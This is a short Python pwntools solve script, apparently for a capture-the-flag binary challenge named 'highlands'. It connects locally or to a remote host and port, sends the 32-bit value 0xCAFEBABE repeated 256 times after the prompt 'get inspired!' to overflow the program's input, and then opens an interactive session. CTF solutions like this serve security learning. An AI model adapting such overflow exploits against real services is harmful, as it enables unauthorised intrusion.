from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./highlands"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = p(0xCAFEBABE, 32) * 0x100
    sla(b'get inspired!', payload)
    check()

if __name__ == "__main__":
    main()
